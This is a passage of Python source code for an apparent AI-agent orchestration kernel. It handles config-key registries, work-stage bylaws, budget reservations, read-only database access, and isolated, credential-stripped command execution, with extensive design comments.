# path's default is 15 s (a harness's lease is an hour); a script's command is the kernel's own
# child, a Chair's cancel is a person waiting for an answer, and a lease sweep must not find a
# live command — so this lane asks every second.
SCRIPT_ALIVE_EVERY_S = 1.0
FAILURE_CAUSES = {
    "harness": "the agent harness crashed, hung, looped or misbehaved",
    "model": "the model endpoint errored, refused, rate-limited, timed out or returned garbage",
    "brief": "the agent misunderstood the task or did not return the result contract",
    "environment": "a missing tool, file, permission, credential or network path",
    "work": "the work itself is impossible, contradictory or underspecified",
}
CONFIG_KEYS = {s: set(v) for s, v in DEFAULT_CONFIG.items() if s not in ("grading", "autonomy", "pipeline")}
CONFIG_KEYS["budget"] |= {"dept", "employee", "unlimited",
                              "max_script_spawns_per_tick"}  # [budget.dept.<slug>], [budget.employee.<id>] overrides
CONFIG_KEYS["scope"].add("dept")   # [scope.dept.<slug>] additions
CONFIG_KEYS["checks"] |= {"dept", "class"}  # [checks.dept.<slug>], [checks.class.<task_class>]
CONFIG_KEYS["smoke"].add("dept")  # [smoke.dept.<slug>]
# [dept.<slug>] -- one level of nesting per department, not the [x.dept.<slug>] shape
# the four sections above use: the section IS the department, so its keys are a flat set.
CONFIG_KEYS["dept"] |= {"entrypoints", "undeclared"}
CONFIG_KEYS["checks"] |= {"dept", "class"}  # [checks.dept.<slug>], [checks.class.<task_class>]
CONFIG_KEYS["smoke"].add("dept")  # [smoke.dept.<slug>]
CONFIG_KEYS["classes"] = set()   # [classes] org = [...], <dept slug> = [...]: checked by lint against departments


def config_owners() -> dict[str, set[str]]:
    """**Every config key the kernel reads, in one place** — the one answer three readers share.

    Measured 2026-11-17, three live readers each computed this by hand:

      * `config._owners()` — `CONFIG_KEYS` + grading + autonomy + pipeline + classes
      * `lint.pack_bind` — `DEFAULT_CONFIG ∪ CONFIG_KEYS`
      * `lint.pack_schema` — `CONFIG_KEYS` + `{grading, autonomy, pipeline, authority}`

    Two of the three were hand-written unions and they had already diverged: the legacy
    `[authority]` section is known to `pack_schema` (which warns it is legacy) and to
    `autonomy.policy` (which still reads it as the pre-autonomy fallback) but unknown to
    `config set`, which answers "not a section this kernel reads" — so a pre-autonomy operator's
    caps could be read and warned about, and not set. `authority` is the *visible* symptom; the
    structural fact is that nothing enforces agreement, so the next new section lands in one
    reader and not the others.

    Derives from the registries and the three owners' own defaults rather than listing a fourth
    union. A section named here with an empty set (`classes`) is still a section: its keys are
    DEPARTMENT SLUGS — data, not settings — so it is declared and its contents are never
    checked for typos.
    """
    from holon.execution import bylaws, grading
    from holon.execution import autonomy as autonomy_mod
    owners: dict[str, set[str]] = {}
    for registry in (DEFAULT_CONFIG, CONFIG_KEYS):
        for section, keys in registry.items():
            names = (set(keys) if isinstance(keys, (set, frozenset, list, tuple))
                     else set(keys) if isinstance(keys, dict) else None)
            if names is not None:
                owners.setdefault(section, set()).update(names)
    owners["grading"] = set(grading.DEFAULTS)
    owners["autonomy"] = set(autonomy_mod.PRESETS["supervised"]) | {"mode"}
    owners["pipeline"] = set(bylaws.PIPELINE_DEFAULTS)
    owners["classes"] = set()
    return owners


def known_sections() -> set[str]:
    """Every section a `holon.toml` may declare — including the legacy ones.

    A SUPERSET of `config_owners()`, and deliberately not equal to it. `[authority]` is the
    pre-autonomy spelling of `[autonomy]`: `autonomy.policy` still reads it as a fallback, so a
    checkout carrying one is not malformed and a reader asking "is this a section at all?" must
    say yes -- otherwise the specific, useful warning ("`[authority]` is legacy: move its keys to
    `[autonomy]`") is replaced by a generic "unknown section", which tells the operator nothing
    about where to go.

    The distinction is the whole point: *known* and *settable* are different questions, and the
    three readers had been answering both with one hand-written set each. `config set` uses
    `config_owners()` and refuses `[authority]`; the schema reader uses this and explains it.
    """
    return {*config_owners(), "authority"}


def _kernel_owns(p: Path) -> bool:
    """True when the kernel's own uid can create a file at `p`.

    The test is POSIX's own rule, not a guess: creating or replacing a file needs write on the
    DIRECTORY, so this asks the directory rather than the file (a read-only file in a writable
    directory is still replaceable, which is exactly the unlink-and-create the export does).
    `os.access` answers as the real uid, so a rule that granted another user access while
    denying this one is reported honestly -- and the boundary's own grant of a harness home as
    an agent write root is precisely that rule. Measured live 2026-11-01: `False` for the
    live harness's adapter-home skills dir (owner the agent user), `True` for a kernel-owned tree.
    """
    d = p if p.is_dir() else p.parent
    while not d.exists():  # the export may name a directory it is about to create
        d = d.parent
        if d.parent == d:
            return False
    return os.access(d, os.W_OK)


def load_config(home: Home) -> dict:
    cfg = json.loads(json.dumps(DEFAULT_CONFIG))
    if home.config_file.exists():
        for section, values in tomllib.loads(home.config_file.read_text()).items():
            if isinstance(values, dict):
                cfg.setdefault(section, {}).update(values)
    return cfg


@dataclass
class Claimed:
    run: dict
    node: dict
    brief_dir: Path
    token: str
    employee: dict | None = None

    @property
    def task(self) -> dict:  # the claimed stage node
        return self.node


def _disk_refusals(run_dir) -> list[dict]:
    """The refusals the harness recorded on its own, in `<run dir>/refusals.jsonl`.

    Measured 2026-10-21: harnesses write this file (one JSON object per refused call) and the
    kernel read nothing — `grep -rn refusals.jsonl holon/` returns zero readers. So a body that
    refused a call and recorded it the harness's way lost the refusal entirely, and with it the
    blocker H-03 promises the verifier. The envelope's own `refusals[]` still wins; this is the
    fallback, and it is read through the same agent-file reader (no symlink hop, bounded size) as
    every other artifact the body leaves.
    """
    from holon.execution import isolation
    try:
        text = isolation.read_agent_file(Path(run_dir) / "refusals.jsonl")
    except (isolation.IsolationError, OSError, ValueError):
        return []
    out = []
    for line in (text or "").splitlines():
        line = line.strip()
        if not line:
            continue
        try:
            one = json.loads(line)
        except ValueError:
            continue  # a truncated last line is not a reason to lose the rest
        if isinstance(one, dict) and one.get("tool"):
            out.append(one)
    return out


class SkillExportError(RuntimeError):
    """A skill file the kernel could not land where it said it did.

    Raised by the export writer when the boundary's write fails: the file a harness loads is gone,
    and an export that reports success for it is a stale skill nobody can see (the failure the
    write-routing was introduced to end). Callers surface this rather than swallow it, so
    `holon skill export` and the refresh on a skill change both stop loudly.
    """
class KernelRules(Rules):
    """The department bylaws deciding which optional stages a piece of work goes through, and the
    feedback loops that fire when work goes wrong."""

    def __init__(self, k: "Kernel"):
        self.k = k

    def breaker_check_for(self, failure_class: str) -> str | None:
        """The rule object Work asks: which `[checks.class]` repairs this failure class.

        `Work._close_run` looks this up on `self.rules` because the kernel is the only thing that
        holds the config; without the delegation every gate from a run failure got `check_id=NULL`
        and could only be cleared by hand.
        """
        return self.k.breaker_check_for(failure_class)

    def script_action_prices(self, work: dict, actions: list[dict],
                             actor: str | None) -> dict[int, tuple[int, list[str], str | None]]:
        return self.k._script_action_prices(work, actions, actor)

    def price_script(self, spec: dict) -> tuple[int, list[str]]:
        """The kernel prices a command; the graph asks. See `Kernel.price_script`."""
        return self.k.price_script(**spec)

    def _pipeline(self, work: dict) -> dict:
        p = {**bylaws.PIPELINE_DEFAULTS, **self.k.config.get("pipeline", {})}
        if work.get("dept_id"):
            g = self.k.org.dept(work["dept_id"]).get("bylaws")
            if g:
                p.update(json.loads(g).get("pipeline") or {})
        return p

    def _has(self, dept_id: str | None, stage: str) -> bool:
        return any(stage in e["stages"] and e["status"] in ("active", "probation")
                   for e in (self.k.org.employees(dept_id) if dept_id else []))

    def _wants(self, work: dict, stage: str, auto: bool) -> bool:
        mode = self._pipeline(work)[stage]
        return mode == "always" or (mode == "auto" and auto and self._has(work.get("dept_id"), stage))

    def _done(self, work: dict, stage: str) -> bool:
        return bool(self.k.work.stages(work["id"], stage, "done"))

    def _needs_research(self, work: dict) -> bool:
        if work.get("task_class") == "playbook-refinement" and work.get("source") == "kernel":
            return False  # its intent is the research: the kernel compiled the evidence
        novel = self.k.work.verified_in_class(work.get("task_class")) < int(
            {**grading.DEFAULTS, **self.k.config.get("grading", {})}["novelty_min_verified"])
        return self._wants(work, "research", novel or work["risk"] in ("high", "irreversible"))

    def _needs_shape(self, work: dict) -> bool:
        return self._wants(work, "shape", work["source"] in (CHAIR, "agent") and not work.get("parent_id"))

    def first_stage(self, work: dict) -> str:
        if self._needs_research(work):
            return "research"
        return "shape" if self._needs_shape(work) else "plan"

    def after_research(self, work: dict) -> str:
        return "shape" if self._needs_shape(work) and not self._done(work, "shape") else "plan"

    def after_shape(self, work: dict, research_requested: bool) -> str:
        if research_requested and not self._done(work, "research") and self._has(work.get("dept_id"), "research"):
            return "research"
        return "plan"

    def _retro(self, work: dict, why: str) -> None:
        if self._wants(work, "retro", True):
            self.k.work.add_retro(work["id"], why)

    def on_rework(self, work: dict, stage: dict, why: str) -> None:
        if stage.get("stage") == "approve":
            if len([s for s in self.k.work.stages(work["id"], "approve") if s["outcome"] == "reject"]) < 2:
                return
        self._retro(work, why)

    def on_finished(self, work: dict) -> None:
        if work["status"] == "failed":
            self._retro(work, f"work failed: {work.get('blocked_reason') or ''}")

    def fast_refusal(self, work: dict) -> str | None:
        """The fast lane skips plan and approval, so only work the kernel itself would grade G0 may take it
        (low risk, a task class with a verified track record); whoever asked for the lane."""
        if not self.k.config["lanes"]["fast"]:
            return "[lanes] fast is off"
        s = self.k.scope(self.k._dept_slug(work.get("dept_id")))
        g = grading.grade_plan(self.k.wconn, work, {"grade": "G0"}, self.k.config,
                               reach=s["roots"], read_only_reach=s["read_roots"])
        return None if g["floor"] == 0 else f"its grade floor is G{g['floor']} ({'; '.join(g['reasons'])})"


def _smoke_payload(raw: str | None) -> tuple[str | None, list[dict]]:
    """(timestamp, rows) from the smoke cache, tolerating any shape it could not parse.

    **ONE READER, BECAUSE THERE WERE THREE AND THEY DISAGREED.** `smoke_results()`,
    `smoke_blocked()` and `smoke_verdict_ts()` each opened this payload themselves, and each
    had its own idea of what it could assume:

      * `smoke_results()` read `cached["ts"]` by direct index -> a cache with no `ts` raised
        `KeyError`, and because that read sits BEFORE the read-only branch it took that door
        down too. Fixed in round 6 by switching to `.get()`, which closed the missing case and
        left the wrong-TYPE case open: `ts and ts > "..."` on an int raises
        `TypeError: '>' not supported between instances of 'int' and 'str'`.
      * `smoke_blocked()` read `cached["results"]` and then `r.get("critical")` on each
        element -- but iterating a dict yields its KEYS, so a `results` that is an object
        raises `AttributeError: 'str' object has no attribute 'get'`. It runs on the path an
        agent's claim takes.
      * `smoke_verdict_ts()` had its own `try/except` that returned the timestamp whatever type
        it was, so an int `ts` reached the doctor's message as "measured at 12345".

    Measured 2026-11-16 through the real CLI: a cache with `{"ts": 12345, "results": []}` made
    `holon --json doctor` -- both doors -- exit 1 with **0 bytes on stdout**, which is the
    loudest failure this CLI has and the one the doctor exists to prevent.

    So: the payload is parsed once, here, and every reader gets the same narrowed answer. A
    timestamp that is not a string is absent; rows that are not objects are dropped. A cache the
    kernel cannot read is a STALE cache, never a crash -- `_smoke_findings` labels whatever it
    served, which is the honest answer and the whole point of dating the verdicts.
    """
    if not raw:
        return None, []
    try:
        cached = json.loads(raw)
    except (ValueError, TypeError):
        return None, []
    if not isinstance(cached, dict):
        return None, []
    ts = cached.get("ts")
    rows = cached.get("results")
    if not isinstance(rows, list):
        return ts if isinstance(ts, str) else None, []
    return (ts if isinstance(ts, str) else None,
            [r for r in rows if isinstance(r, dict)])


class Kernel:
    def __init__(self, home: Home, actor: str = CHAIR, readonly: bool = False,
                 allow_behind: bool = False):
        self.home = home
        self.actor = actor
        # AGENTS.md: "read live state only with mode=ro ... before you conclude." An audit,
        # a doctor run and a survey all reason about state that already exists, and every
        # one of them used to construct the write side of it: `connect` defaults to
        # read-write and `migrate` then runs DDL (`CREATE TABLE IF NOT EXISTS
        # schema_migrations`, an `ALTER TABLE ... ADD COLUMN checksum`, `UPDATE ... SET
        # checksum`) on every connection, so a probe that only reads leaves the db it
        # probed with a fresh `-wal` and its own migration stamps. `readonly=True` opens
        # `mode=ro` for both databases and skips migration: the kernel's read-only path
        # stays read-only. Writers (the heartbeat, a CLI command, the MCP server) take
        # the default, so no behaviour changes.
        self.readonly = readonly
        if not readonly:
            home.ensure()
        self.wconn = connect(home.work_db, readonly=readonly)
        self.mconn = connect(home.memory_db, readonly=readonly)
        # `if True` was here until 2026-11-04, and it was a lie: this docstring said
        # `readonly=True` "skips migration", the 2026-10-30 ledger row repeated it, and no
        # guard asserted it -- because the one guard that would have (a read-only kernel on an
        # instance with migrations pending) could not have passed against the live crash the
        # row was fixing. `db.migrate` then guarded itself, which made the call harmless
        # instead of fatal and turned the masked condition into a schema that was never
        # created: measured as `no such table: departments` in `org.bootstrap()` when a
        # read-only Kernel was constructed over an unmigrated db. A caller that forgets must
        # get a no-op (that is `db.migrate`'s guard), and a Kernel that KNOWS it is read-only
        # must not call it at all.
        # `allow_behind` IS FOR `holon migrate` AND NOTHING ELSE. MEASURED LIVE 2026-11-23: the
        # gate below raises on any writable open of a database with a pending migration, and
        # `cmd_migrate` receives an ALREADY-CONSTRUCTED Kernel -- so the one command whose entire
        # purpose is to resolve that state refused to run, telling the operator to run
        # `holon migrate`. Every command on the instance was dead until someone edited the database
        # by hand, and the message named a command that could not execute. No test caught it,
        # because the suite proves the REFUSAL and never runs the recovery.
        #
        # The caller that passes this is `cmd_migrate`, which snapshots first (unless `--yes`) and
        # then calls `db.migrate` itself. It is not a general escape hatch: it is not reachable from
        # the CLI except on that one verb, and the gate's whole point -- that opening a database
        # must never be a request to migrate -- is untouched for every other path.
        if not readonly and not allow_behind:
            # R7: a NEW database is initialised here; an ESTABLISHED one that is behind REFUSES.
            # This call was `migrate(...)`, so any writable process that opened an instance upgraded
            # it -- measured 2026-11-18, when 0032 rode in before its `vocab.py` update and broke
            # every kernel call for hours, with no snapshot to go back to. Opening the database was
            # the request; nothing had asked for the migration.
            db.init_or_check(self.wconn, "work")
            db.init_or_check(self.mconn, "memory")
        self.config = load_config(home)
        autonomy.policy(self.config)  # fail fast on a bad [autonomy] section
        self.work = Work(self.wconn, actor, KernelRules(self))
        # THE BREAKER IS LIVE ONLY WHEN THE CHAIR ARMED IT. `healing.breaker_enabled` defaults to
        # false, and the default holds: the heartbeat imports the working tree, so a gate nobody
        # tested must not start refusing claims on the next tick. With it off, `work.breaker` is
        # None and every gate call is a no-op -- which is exactly what the code read as before the
        # flag existed, so an instance that upgrades is unchanged until the Chair decides.
        if self.config.get("healing", {}).get("breaker_enabled") is True:
            from holon.execution import breaker as _breaker
            self.work.breaker = _breaker.Breaker(self.wconn)
        # The lifecycle table, read through one object so the flip has one writer (its docstring
        # says why). Constructed whether or not the breaker is armed: `lifecycle list` is a
        # read surface and must work on an instance that has never enabled healing.
        # GUARDED: an instance created before the table existed must still boot. A kernel that
        # refuses to start because a governance table is missing takes the whole estate down for
        # a feature nothing has enabled yet.
        from holon.execution import lifecycle as _lc
        try:
            self.lifecycle = _lc.Lifecycle(self.wconn)
        except Exception:
            self.lifecycle = None
        self.memory = Memory(self.mconn)
        # M-5/M-7: the memory budget and the review window are policy, so they are read here rather
        # than defaulted inside the capability. `0` means OFF, the file's convention for a ceiling
        # nobody has named; the slots carry real defaults because a budget of zero would be a
        # different product rather than an unset one.
        self.memory.review_window_days = int(self.config["memory"].get("review_days", mem.DEFAULT_REVIEW_DAYS) or 0)
        self.memory.steering_slots = int(self.config["memory"].get("steering_slots", mem.DEFAULT_STEERING_SLOTS) or 0)
        self.memory.novelty_slots = int(self.config["memory"].get("novelty_slots", mem.DEFAULT_NOVELTY_SLOTS) or 0)
        self.memory.steering_chars = int(self.config["memory"].get("steering_chars", mem.DEFAULT_STEERING_CHARS) or 0)
        # The dream pass (0009). Constructed here so the CLI and the loop reach it the same way, and
        # so it shares the memory connection -- the analyzer reads items through it and the organizer
        # writes through Memory, one writer.
        from holon.capabilities import dream as _dream

        self.dream = _dream.Dream(self.mconn, self.home)
        # G5: scoped rules are off unless armed. A mechanism that changes what every brief says is
        # deliberate, not an upgrade side effect.
        self.memory.rules_enabled = bool(self.config["memory"].get("rules_enabled", False))
        self.org = Org(self.wconn, actor, self.config, self.home)
        # An approved widening CHANGES THE TABLE, so it re-derives like every other writer:
        # the rows naming that approver were addressed to the ceiling it just moved.
        self.work.appliers["authority"] = lambda a: (
            self.org.write_authority(a["approver"], a["task_class"], a["max_grade"], a["reason"]),
            self.reroute_approvals(actor="kernel"))
        self.work.appliers["employee_status"] = self._apply_status
        self.work.appliers["operation"] = self._apply_operation
        # THE CIRCUIT MUST OUTLIVE THE PROCESS. Every tick/claim/run-script is a
        # short-lived CLI invocation, so an in-memory breaker forgot every 429 the
        # previous process had seen and each spawned agent hammered the failing lane.
        from holon.core.circuit import ProviderCircuit, RateLimitTracker
        self.decider = Decider(self.config["classifier"],
                               circuit=ProviderCircuit(path=self.home.runtime_dir / "circuit.sqlite3"),
                               rate_limits=RateLimitTracker(path=self.home.runtime_dir / "rate_limits.sqlite3"))
        self.work.run_terminated = self._release_run_budget
        self._build_cache: dict[str, str | None] = {}   # driver → harness build (H10), one probe per process
        self._budget_ledger = None
        self._validation_cache = None
        self._command_ledger = None
        self.skills = Library(home)
        self.schedules = Schedules(self.wconn, actor, self.home)
        # The audit trail's two acts. `holon audit walk` reads through `db.walk_chain` and this
        # capability carries the two writes a break calls for (G2.2/G2.3). Registered even in
        # read-only mode, and the read-only refusal lives in the capability's writer: a probe
        # asking for the method gets the kernel's refusal rather than an AttributeError.
        from holon.integrity.audit import Audit
        self.audit = Audit(self.wconn, actor, home, readonly=readonly)
        if not readonly:
            self.org.bootstrap()
        self.auth = security.Auth(self.wconn, home)

    @property
    def budget_ledger(self):
        if self._budget_ledger is None:
            from holon.execution.budget import BudgetLedger
            self._budget_ledger = BudgetLedger(self.home.runtime_dir / "budgets.sqlite3")
        return self._budget_ledger

    @property
    def validation_cache(self):
        if self._validation_cache is None:
            self._validation_cache = staleness.ValidationCache(
                self.home.runtime_dir / "validation_cache.sqlite3"
            )
        return self._validation_cache

    @property
    def command_ledger(self):
        if self._command_ledger is None:
            from holon.execution.command_ledger import CommandLedger
            self._command_ledger = CommandLedger(self.home.runtime_dir / "commands.sqlite3")
        return self._command_ledger

    def _effective_grade_for_promotion(self, work: dict) -> str:
        """The grade this work was APPROVED at, as a `G<n>` label for `is_critical_change`.

        The plan stage's `grade` is the effective grade the kernel computed and the approver acted
        on (`max(floor, proposed)`), so it is the number the promotion's criticality test must
        see. An unplanned work (no approved plan, as with the fast lane) reads G0: with no planner
        proposed a grade and no plan to audit, the path heuristics in `is_critical_change` decide.
        """
        plan = self.work.approved_plan(work["id"])
        grade = plan.get("grade") if plan else None
        return f"G{grade}" if isinstance(grade, int) else "G0"

    def _release_path_claims(self, run_id: str) -> None:
        """Drop this run's path claims; the run still ends, so a failure only reports."""
        try:
            from holon.execution import workspace
            workspace.PathClaimRegistry(self.home.runtime_dir / "claims.sqlite3").release_owner(run_id)
        except Exception as e:      # the run still ended; the leak is reported, not hidden
            try:
                with write_txn(self.wconn):
                    self.work._event("run", run_id, None, None,
                                     f"path-claim release failed: {type(e).__name__}: {e}")
            except Exception:
                pass

    def _release_run_budget(self, run_id: str) -> None:
        """An abnormal run end drops its reservation AND its path claims.

        `release_owner` used to run only on the happy submit path, so an agent that was
        killed or timed out held its file claims for the full 3600 s lease and starved
        parallel workers that wanted the same paths. The terminal transition is the one
        event every abnormal end passes through, so both releases are bound there.
        """
        if not self.readonly:
            self.budget_ledger.release(run_id)
        self._release_path_claims(run_id)

    def _reconcile_budget_orphans(self) -> list[str]:
        """Release reservations whose run is already terminal.

        The release hook covers every transition that goes through `Work._close_run`,
        but a process killed between `reserve` and `_close_run` leaves a pending row
        whose run has stopped. Reconciling here means one crashed claim can no longer
        lock its department out of every future claim.
        """
        if self.readonly:
            return []
        released: list[str] = []
        for run_id in self.budget_ledger.pending_run_ids():
            row = self.wconn.execute("SELECT status FROM runs WHERE id=?", (run_id,)).fetchone()
            if row is None or row["status"] != "running":
                self.budget_ledger.release(run_id)
                released.append(run_id)
        return released

    def _cumulative_budget(self, slug: str | None):
        if not slug:
            return None, None
        cap = self.budget(slug)
        max_tok = int(cap.get("max_tokens_per_dept_per_day") or 0)
        max_usd = float(cap.get("max_usd_per_dept_per_day") or 0.0)
        if max_tok <= 0 and max_usd <= 0.0:
            return None, None
        from holon.execution.budget import BudgetLiability, BudgetPolicy
        res_tok = int(cap.get("reservation_tokens_per_run") or cap.get("tokens_per_run") or 0)
        res_usd = float(cap.get("reservation_usd_per_run") or cap.get("cost_per_run") or 0.0)
        pol = BudgetPolicy(
            max_tokens=max_tok if max_tok > 0 else None,
            max_usd=max_usd if max_usd > 0.0 else None,
        )
        allowance = BudgetLiability(
            tokens=res_tok if max_tok > 0 and res_tok > 0 else None,
            usd=res_usd if max_usd > 0.0 and res_usd > 0.0 else None,
            cost_state="known" if ((max_tok <= 0 or res_tok > 0) and (max_usd <= 0.0 or res_usd > 0.0)) else "unknown",
        )
        return pol, allowance

    def close(self) -> None:
        # through db.close, not conn.close: a read-only connection's record is dropped with the
        # object, so a later connection handed the same id cannot look read-only to a write path
        db_close(self.wconn)
        db_close(self.mconn)

    # ── helpers ───────────────────────────────────────────────────────────
    @property
    def isolation(self) -> dict | None:
        """{"agent_user", "broker", "runner"} when agents run as their own user, else None."""
        c = self.config["isolation"]
        iid = self.auth.instance_id
        # The account the root script records when it creates the agent user. The activation's
        # one manual step (measured 2026-10-26) was copying the `[isolation]` block into
        # holon.toml by hand: the script runs as root, the config is this user's file, so it
        # could only `echo` the block. The Chair ruled the step automatable, so the script now
        # writes the name it creates into `$HOLON_HOME/isolation/agent-user` (chowned here) and
        # this accessor adopts it when the config is silent. The config always wins — an
        # operator who wrote a name keeps it — and a record naming no account on this host is
        # refused, because fencing a user that does not exist would break every dispatch.
        agent_user = c["agent_user"]
        if not agent_user:
            record = self.home.root / "isolation" / "agent-user"
            try:
                named = record.read_text().strip()
            except OSError:
                named = ""
            if named:
                try:
                    pwd.getpwnam(named)
                except KeyError:
                    return None
                agent_user = named
        if not agent_user:
            return None
        # The ADDRESS the runner serves is the one the root script recorded, when the config is
        # silent -- the same rule as the account, and for the same reason: the unit reads this
        # address AT START (one `holon-runner.service`, re-pointed rather than duplicated), so
        # the address the kernel asks for and the address the runner serves are the same fact
        # from one place. The config always wins.
        runner = c["runner"]
        if not runner:
            try:
                runner = (self.home.root / "isolation" / "runner-address").read_text().strip()
            except OSError:
                runner = ""
        return {"agent_user": agent_user, "broker": c["broker"] or f"@holon-broker-{iid}",
                "runner": runner or f"@holon-runner-{iid}"}

    def exec_argv(self, argv: list[str], *, cwd: str, env: dict | None = None,
                  timeout_s: float = 300.0) -> tuple[int, str]:
        """Run an argv the kernel resolved itself, fenced the same way the script lane is.

        WHY THIS EXISTS SEPARATELY FROM `_exec`
        --------------------------------------
        `_exec` takes a command STRING and hands it to `drivers.execute`, which is right for a
        script-lane command an operator typed. A caller that already resolved a path to a real
        file (a declared department entry point) must NOT re-render it into a shell string: the
        path is data, and quoting it back into a command line is where an injection would live.

        What it inherits from `_exec`, and why it matters:
          * `_check_env()` -- the ALLOWLIST. Measured 2026-11-12: a script-lane command saw
            HOLON_CHAIR_KEY_FILE, AWS_SECRET_ACCESS_KEY and a provider key, read the Chair key,
            and a fragment landed IN THE WORK'S OUTPUT. `dept run` originally passed
            `dict(os.environ)`, which reintroduced exactly that.
          * `isolation.run` -- as the AGENT user when isolation is on. `dept run` originally
            called `subprocess.run` directly, so an isolated agent reaching it through the
            broker got a script running as the KERNEL user, defeating BYLAWS §11. It is actor
            `employee` and therefore in `agent_commands()`: measured 2026-11-16, one of 76
            commands an isolated agent may call.
        """
        import subprocess
        environ = {**self._check_env(), **(env or {})}
        iso = self.isolation
        if iso:
            code, out, err = isolation.run(iso["runner"], argv, cwd, environ, timeout_s)
            return code, out + err
        try:
            proc = subprocess.run(argv, cwd=cwd, env=environ, timeout=timeout_s,
                                  capture_output=True, text=True)
        except subprocess.TimeoutExpired:
            return 124, "timed out"
        return proc.returncode, (proc.stdout or "") + (proc.stderr or "")

    def _exec(self, cmd: str, cwd: str, env: dict, timeout_s: float, alive=None,
              alive_every_s: float | None = None) -> tuple[int, str]:
        iso = self.isolation
        poll = {"alive_every_s": alive_every_s} if alive_every_s is not None else {}
        if iso:
            # the same safe base the non-isolated branch gets: `_check_env` strips the Chair,
            # employee and run credentials and adds HOLON_HOME — and carries PATH, without which
            # a spawn sees only the shell's built-in default (measured live 2026-10-26:
            # /usr/local/sbin:/usr/local/bin:/usr/bin, omitting ~/.local/bin where every granted
            # harness lives, so a bare `sourcehound` failed with 127 though the binary was
            # granted; the caller's env still overrides any name). The runner adds nothing.
            code, out, err = isolation.run(iso["runner"], cmd, cwd, {**self._check_env(), **env}, timeout_s,
                                           alive=alive, **poll)
        else:
            code, out, err = drivers.execute(cmd, cwd, {**self._check_env(), **env}, timeout_s,
                                             alive=alive, **poll)
        return code, out + err

    def _dept_scope(self, dept_id: str | None) -> str | None:
        return f"dept:{self.org.dept(dept_id)['slug']}" if dept_id else None

    def _dept_slug(self, dept_id: str | None) -> str | None:
        return self.org.dept(dept_id)["slug"] if dept_id else None

    def claimant(self, employee_id: str | None) -> tuple[Claimant, dict | None]:
        if not employee_id:
            return Claimant(), None
        e = self.org.employee(employee_id)
        if e["status"] not in ("active", "probation"):
            raise TransitionError(f"employee {employee_id} is {e['status']}")
        # NO `org.ceo()` LOOKUP HERE. It fed `Claimant.is_ceo`, which nothing read, so every claim
        # in the instance paid for a query whose answer was discarded. `in_executive` is the field
        # the claim's SQL reads, and it comes from the employee row already in hand.
        return Claimant(id=e["id"], dept_id=e["dept_id"], stages=tuple(e["stages"]),
                        in_executive=e["dept"] == EXECUTIVE,
                        task_classes=tuple(e["task_classes"]) if e.get("task_classes") else None), e

    def identity(self, employee_id: str) -> str:
        e = self.org.employee(employee_id)
        mgr = self.org.employee(e["reports_to"]) if e.get("reports_to") else None
        auth = [r for r in self.org.authority_table() if r["approver"] == approver_ref(e["id"])]
        return identity_card(e, mgr, auth, self.org.review(e["id"]), self.org.predecessors(e["id"]))

    # ── decisions (the Chair's gate, and any delegated approver's) ────────
    def decide(self, ref: str, decision: str, note: str | None = None, recurring: bool = False,
               review_run: str | None = None) -> dict:
        out = self.work.decide(ref, decision, note, recurring, review_run)
        work, approval = out["work"], out["approval"]
        if out["operations"]:
            author = (self.work.output(out["plan"]["id"]) or {"body": {}})["body"].get("author")
            out["operations"] = self._operations_from_items(out["operations"], out["decider"],
                                                        f"emp:{author}" if author else out["decider"])
        author = (self.work.output(out["plan"]["id"]) or {"body": {}})["body"].get("author")
        self.memory.record_review(work, author, decision + "d", note, self._dept_scope(work["dept_id"]))
        if decision == "approve" and out["decider"] != CHAIR and out["decider"] == approval["approver"] \
                and self.org.should_sample(approval["id"], work["dept_id"]):
            with write_txn(self.wconn):
                self.wconn.execute("INSERT OR IGNORE INTO audit_samples (task_id, approver, sampled_at) VALUES (?,?,?)",
                                   (approval["id"], out["decider"], now()))
            out["audit_sampled"] = True
        return out

    def approve(self, ref: str, note: str | None = None, recurring: bool = False, review_run: str | None = None):
        return self.decide(ref, "approve", note, recurring, review_run)

    def reject(self, ref: str, note: str, review_run: str | None = None) -> dict:
        return self.decide(ref, "reject", note, review_run=review_run)

    def regrade(self, ref: str, grade: int, note: str) -> dict:
        if self.actor != CHAIR:
            raise TransitionError("only the Chair regrades plans")
        approval = self.work.resolve_approval(ref)
        work = self.work.get(approval["parent_id"])
        author = self.work.plan_for_approval(approval["id"])["output"]["body"].get("author")
        approver = self.org.resolve_approver(work, grade, author)
        return self.work.set_grade(approval["id"], grade, approver, note)

    def answer(self, ref: str, text: str) -> dict:
        work = self.work.work_of(ref)
        question = work.get("blocked_reason") or "planner question"
        work = self.work.answer(ref, text)
        scope = work.get("project_ref") or self._dept_scope(work["dept_id"]) or "org"
        self.memory.add_item(scope, "decision", f"Q: {question}\nA: {text}", self.actor, confidence="high")
        return work

    def verify(self, ref: str, verdict: str, note: str, run_id: str | None = None) -> dict:
        out = self.work.verify(ref, verdict, note, run_id)
        if out["work"]["status"] == "done":
            out["skill_changes"] = self.apply_skill_changes(out["work"])
            self._register_guard(out["work"])
        plan = self.work.approved_plan(out["work"]["id"])
        change = None
        decider = plan["approval"]["decided_by"] if plan else None
        if decider and decider.startswith("emp:"):
            change = self._earned_authority(decider, out["work"].get("task_class"))
        return {**out, "authority_change": change}

    def _register_guard(self, work: dict) -> None:
        """K-2: an incident's verified fix may register one guard — the fixer's `guard` field names a
        [checks.class] entry (the Chair authored the command; the fixer only names it, because the
        heartbeat runs guards as its own user). The heartbeat runs it forever; a failure reopens the
        incident. A fix that registers nothing is a doctor warning until waived."""
        if work.get("task_class") != "incident":
            return
        ex = self.work.latest(work["id"], "execute")
        body = (self.work.output(ex["id"]) or {}).get("body") or {} if ex else {}
        g = body.get("guard")
        if not isinstance(g, dict) or not g.get("check"):
            return
        name = (g.get("name") or work["title"][:60]).strip()
        with write_txn(self.wconn):
            self.wconn.execute("INSERT OR REPLACE INTO guards VALUES (?,?,?,?,?)",
                               (work["id"], name, g["check"], int(g.get("timeout") or 60), now()))
            self.work._event("work", work["id"], None, None, f"guard registered: {name} ({g['check']})")

    def _write_reach_manifest(self) -> None:
        """Write the roots the AGENT is owed read access to, where the agent can read them.

        WHY A FILE AND NOT A DERIVATION IN THE PROBE. A `[checks.class]` command runs through the
        runner -- as the AGENT, with `HOLON_HOME` set (measured 2026-11-24: `id -un` inside `_exec`
        returns the agent user). The agent cannot read the kernel's database, and must not: law 3
        gives the kernel sole write and every other capability read-only. So a probe that derived
        its own root list would need the one file the boundary exists to withhold.

        MEASURED: `[isolation] reads` declares 17 roots while `isolation.reach(k)` derives **86** --
        it adds the distribution tree, the scope roots, each pooled unit's directory and the
        runner's own address. A probe reading the config checked 17 of 86, so a `permission`-class
